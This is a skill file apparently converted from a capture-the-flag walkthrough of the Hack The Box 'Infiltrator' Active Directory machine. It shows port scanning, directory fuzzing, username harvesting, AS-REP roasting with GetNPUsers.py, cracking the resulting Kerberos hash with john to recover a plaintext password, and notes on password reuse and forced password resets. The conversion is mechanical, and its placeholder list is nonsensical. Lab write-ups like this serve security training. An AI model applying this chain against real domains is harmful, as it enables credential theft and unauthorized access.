---
id: challenge-walkthrough-9ee93e
name: Walkthrough (b777b9)
description: Page check All right, there is nothing interesting. Then we successfully find the valid user l.clark@infiltrator.htb Here we go, we get WAT?watismypass! But there is nothing interesting from this user, I guess we can check is there anyone reuse this password. That means we have to Synchronize time with the target domain sudo ntpdate infiltrator.htb Then we finally find something interesting here D.anderson can control the group Marketing Disgit And the group Marketing Digital only has the user E.rodriguez That means we can change the password of E.rodriguez by D.anderson Let's following the hi
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [ffuf, dirb, curl, python, file, john, evil-winrm]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-15c24b3fb28d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket, bloodhound]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-15c24b3fb28d.json` (`TECH-1919CF5A4AAC039B`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 80/tcp open http Microsoft IIS httpd 10.0 |_http-server-header: Microsoft-IIS/10.0 | http-methods: |_ Potentially risky methods: TRACE |_http-title: Infiltrator.htb 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-04-17 03:06:24Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: infiltrator.htb0., Sit

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
ffuf -u http://infiltrator.htb/FUZZ -w /usr/share/dirb/wordlists/common.txt

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://infiltrator.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/dirb/wordlists/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

                        [Status: 200, Size: 31235, Words: 13845, Lines: 617, Duration: 68ms]
assets                  [Status: 301, Size: 153, Words: 9, Lines: 2, Duration: 45ms]
index.html              [Status: 200, Size: 31235, Words: 13845, Lines: 617, Duration: 110ms]
:: Progress: [4614/4614] :: Job [1/1] :: 784 req/sec :: Duration: [0:00:05] :: Errors: 0 ::
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl -s http://infiltrator.htb/ | xmllint --html --xpath "//div/div/h4" -

.01 David Anderson
.02 Olivia Martinez
.03 Kevin Turner
.04 Amanda Walker
.05 Marcus Harris
.06 Lauren Clark
.07 Ethan Rodriguez

David Anderson
Olivia Martinez
Kevin Turner
Amanda Walker
Marcus Harris
Lauren Clark
Ethan Rodriguez
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: david_anderson@infiltrator.htb david.anderson@infiltrator.htb d_anderson@infiltrator.htb d.anderson@infiltrator.htb olivia_martinez@infiltrator.htb olivia.martinez@infiltrator.htb o_martinez@infiltrator.htb o.martinez@infiltrator.htb kevin_turner@infiltrator.htb kevin.turner@infiltrator.htb k_turner@infiltrator.htb k.turner@infiltrator.htb amanda_walker@infiltrator.htb amanda.walker@infiltrator.htb a_walker@infiltrator.htb a.walker@infiltrator.htb marcus_harris@infiltrator.htb marcus.harris@infiltrator.htb m_harris@infiltrator.htb m.harris@infiltrator.htb lauren_clark@infiltrator.htb lauren.clark@infiltrator.htb l_clark@infiltrator.htb l.clark@infiltrator.htb ethan_rodriguez@infiltrator.htb ethan.rodriguez@infiltrator.htb e_rodriguez@infiltrator.htb e.rodriguez@infiltrator.htb

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** GetNPUsers.py infiltrator.htb/ -no-pass -usersfile user.txt -dc-ip {target_ip} [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database) [-] User d.anderson@infiltrator.htb doesn't have UF_DONT_REQUIRE_PREAUTH set [-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client 

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
john clark.hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 128/128 ASIMD 4x])
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
WAT?watismypass! ($krb5asrep$23$l.clark@infiltrator.htb@INFILTRATOR.HTB)
1g 0:00:00:09 DONE (2025-04-17 23:19) 0.1010g/s 1061Kp/s 1061Kc/s 1061KC/s WAYHEY..WASHIDA
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

## Placeholders to review

`FUZZ`, `GET`, `REP`, `MD4`, `RC4`, `PBKDF2`, `SHA1`, `ASIMD`, `WAT`, `INFILTRATOR`, `HTB`, `DONE`, `WAYHEY`, `WASHIDA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
